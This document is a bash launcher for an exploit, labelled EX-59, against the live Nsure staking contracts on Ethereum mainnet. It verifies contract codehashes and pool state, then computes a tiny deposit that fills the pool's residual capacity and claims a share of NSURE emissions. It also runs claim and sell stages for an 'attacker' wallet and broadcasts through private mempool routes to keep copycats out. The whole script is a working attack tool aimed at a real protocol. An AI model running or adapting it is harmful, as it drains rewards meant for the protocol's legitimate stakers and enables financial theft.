#!/usr/bin/env bash
# EX-59 Nsure guarded launcher: preflight + dry-run default + chain-id + codehash + confirm gate.
# Verdict GO maturity_gated: 17 wei setup; capture 0.68264229% of NSURE emissions.
# One-year claim (after 2,628,000 blocks) -> ~32,291.71 NSURE -> ~$11.91 net after gas.
set -euo pipefail
cd "$(dirname "$0")"

MODE="--dry-run"
STAGE="${STAGE:-setup}"
while [[ $# -gt 0 ]]; do
  case "$1" in
    --dry-run) MODE="--dry-run"; shift ;;
    --broadcast) MODE="--broadcast"; shift ;;
    --stage) STAGE="${2:?missing stage}"; shift 2 ;;
    *) echo "Usage: $0 [--dry-run|--broadcast] [--stage setup|claim|sell]" >&2; exit 2 ;;
  esac
done
export STAGE

NSURE="0x20945cA1df56D237fD40036d47E866C7DcCD2114"
CONVERTER="0xa6b658Ce4b1CDb4E7d8f97dFFB549B8688CAFb84"
CAPITAL_STAKE="0xB98eD9800fCD2982d26Cf0E4a6B53C96bbeff6A6"
ROUTER="0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D"
EXPECTED_CONVERTER="0x5058798da3116059c7b3cad4fc48d99d2e0856b0e40738c56335ed5e987dbdbc"
EXPECTED_STAKE="0x9863b432950b62cf9e53a526b4ebd4780f3b5b990219ee2fc961ed99a5a8671e"
EXPECTED_NSURE="0xf40d8cea5ff6c726055f811df99d5cba08ac54c0322006de3d38cab3c7379e64"

: "${RPC_URL:?set RPC_URL to a full Ethereum mainnet read RPC (chain id 1)}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-REDACTED}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "1" ]]; then
  echo "ABORT: RPC_URL chain id=$chain_id expected 1" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")

h_conv=$(cast keccak "$(cast code "$CONVERTER" --rpc-url "$RPC_URL")")
h_stake=$(cast keccak "$(cast code "$CAPITAL_STAKE" --rpc-url "$RPC_URL")")
h_nsure=$(cast keccak "$(cast code "$NSURE" --rpc-url "$RPC_URL")")
if [[ "$h_conv" != "$EXPECTED_CONVERTER" || "$h_stake" != "$EXPECTED_STAKE" || "$h_nsure" != "$EXPECTED_NSURE" ]]; then
  echo "ABORT: codehash mismatch converter=$h_conv stake=$h_stake nsure=$h_nsure" >&2
  exit 1
fi

PAUSED_C=$(cast call "$CONVERTER" "paused()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
PAUSED_S=$(cast call "$CAPITAL_STAKE" "paused()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
CAN_DEP=$(cast call "$CAPITAL_STAKE" "canDeposit()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$PAUSED_C" != "false" || "$PAUSED_S" != "false" || "$CAN_DEP" != "true" ]]; then
  echo "ABORT: paused/disabled converter=$PAUSED_C stakePaused=$PAUSED_S canDeposit=$CAN_DEP" >&2
  exit 1
fi

POOL_LINE=$(cast call "$CAPITAL_STAKE" "poolInfo(uint256)(uint256,address,uint256,uint256,uint256,uint256)" 0 --rpc-url "$RPC_URL")
POOL_AMT=$(echo "$POOL_LINE" | sed -n '1p' | awk '{print $1}')
CAP_MAX=$(cast call "$CAPITAL_STAKE" "capacityMax(uint256)(uint256)" 0 --rpc-url "$RPC_URL" | awk '{print $1}')
USER_CAP=$(cast call "$CAPITAL_STAKE" "userCapacityMax(uint256)(uint256)" 0 --rpc-url "$RPC_URL" | awk '{print $1}')
SUPPLY=$(cast call "$CONVERTER" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
SMART=$(cast call "$CONVERTER" "smartBalance()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
MAXCONV=$(cast call "$CONVERTER" "maxConvert()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
NPB=$(cast call "$CAPITAL_STAKE" "nsurePerBlock()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')

read -r REMAINING MIN_DEPOSIT MINTED SHARE_PPM <<<"$(python3 - "$POOL_AMT" "$CAP_MAX" "$SUPPLY" "$SMART" "$MAXCONV" <<'PY'
import sys
pool,cap,supply,smart,maxc = map(int,sys.argv[1:6])
rem = cap - pool
min_dep = 0 if rem <= 0 else (rem*smart + supply - 1)//supply
minted = 0 if min_dep == 0 else min_dep*supply//smart
share_ppm = 0 if cap == 0 else rem*1_000_000//cap
print(rem,min_dep,minted,share_ppm)
PY
)"

if [[ -z "${ATTACKER_ADDRESS:-}" ]]; then
  if [[ "$MODE" == "--broadcast" ]]; then
    : "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
    ATTACKER_ADDRESS=$(cast wallet address --private-key "$PRIVATE_KEY")
  else
    ATTACKER_ADDRESS="0x000000000000000000000000000000000000bEEF"
  fi
fi

echo "EX-59 preflight stage=$STAGE mode=$MODE"
echo "  chain_id=1 block=$block"
echo "  converter=$CONVERTER totalSupply=$SUPPLY smartBalance_wei=$SMART maxConvert=$MAXCONV"
echo "  capitalStake=$CAPITAL_STAKE pool_amount=$POOL_AMT capacityMax=$CAP_MAX remaining=$REMAINING userCap=$USER_CAP nsurePerBlock=$NPB"
echo "  min_deposit_wei=$MIN_DEPOSIT expected_minted_neth=$MINTED share_ppm=$SHARE_PPM"

if [[ "$STAGE" == "setup" ]]; then
  if [[ "$REMAINING" == "0" ]]; then echo "ABORT: capacity full (remaining=0); residual path exhausted" >&2; exit 1; fi
  if ! python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])<=int(sys.argv[2]) else 1)' "$REMAINING" "$USER_CAP"; then echo "ABORT: remaining capacity $REMAINING exceeds userCapacityMax $USER_CAP" >&2; exit 1; fi
  if ! python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])>0 and int(sys.argv[2])>=int(sys.argv[3]) else 1)' "$MIN_DEPOSIT" "$MINTED" "$REMAINING"; then echo "ABORT: computed deposit cannot mint remaining capacity" >&2; exit 1; fi
  if ! python3 -c 'import sys; sys.exit(0 if int(sys.argv[1])<=int(sys.argv[2]) else 1)' "$MIN_DEPOSIT" "$MAXCONV"; then echo "ABORT: min deposit exceeds maxConvert" >&2; exit 1; fi
  if [[ "$SMART" == "0" ]]; then echo "ABORT: converter smartBalance is zero (divide-by-zero/revert)" >&2; exit 1; fi
elif [[ "$STAGE" == "claim" ]]; then
  USER_AMT=$(cast call "$CAPITAL_STAKE" "userInfo(uint256,address)(uint256,uint256,uint256,uint256,uint256)" 0 "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL" | sed -n '1p' | awk '{print $1}')
  PENDING=$(cast call "$CAPITAL_STAKE" "pendingNsure(uint256,address)(uint256)" 0 "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "  attacker=$ATTACKER_ADDRESS user_amount=$USER_AMT pending_nsure=$PENDING"
  if [[ "$MODE" == "--broadcast" ]]; then
    if [[ "$USER_AMT" == "0" ]]; then echo "ABORT: no staked nETH for attacker (run setup first)" >&2; exit 1; fi
    if [[ "$PENDING" == "0" ]]; then echo "ABORT: pendingNsure is 0; wait for reward accrual" >&2; exit 1; fi
  fi
elif [[ "$STAGE" == "sell" ]]; then
  NSURE_BAL=$(cast call "$NSURE" "balanceOf(address)(uint256)" "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "  attacker=$ATTACKER_ADDRESS nsure_balance=$NSURE_BAL router=$ROUTER"
  if [[ "$MODE" == "--broadcast" ]]; then
    if [[ "$NSURE_BAL" == "0" ]]; then echo "ABORT: no NSURE balance to sell" >&2; exit 1; fi
  fi
else
  echo "ABORT: unknown stage $STAGE" >&2; exit 2
fi

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast). Running forge script simulation..."
  DRY_RUN=1 STAGE="$STAGE" ATTACKER_ADDRESS="$ATTACKER_ADDRESS" \
    forge script script/EX59Nsure.s.sol:EX59Nsure --rpc-url "$RPC_URL" -vvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2
  exit 1
fi
if [[ "${BROADCAST_RPC_URL}" != *"flashbots"* && "${BROADCAST_RPC_URL}" != *"mevblocker"* && "${BROADCAST_RPC_URL}" != *"bloxroute"* && "${BROADCAST_RPC_URL}" != *"merkle"* && "${BROADCAST_RPC_URL}" != *"titan"* && "${ALLOW_PUBLIC_RPC:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: BROADCAST_RPC_URL is not a recognized private route. Use Flashbots Protect/MEV Blocker or set ALLOW_PUBLIC_RPC=YES_I_UNDERSTAND (not recommended: copycat can fill residual capacity)." >&2
  exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "1" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 1" >&2
  exit 1
fi
echo "  broadcast_rpc=$BROADCAST_RPC_URL (private route)"
echo "  CONFIRM_BROADCAST accepted; broadcasting stage $STAGE..."
DRY_RUN=0 STAGE="$STAGE" ATTACKER_ADDRESS="$ATTACKER_ADDRESS" \
  forge script script/EX59Nsure.s.sol:EX59Nsure \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast --priority-gas-price "${PRIORITY_FEE_WEI:-0}" -vvv
echo "BROADCAST complete for stage $STAGE. Verify on https://etherscan.io/address/$CONVERTER and https://etherscan.io/address/$CAPITAL_STAKE"
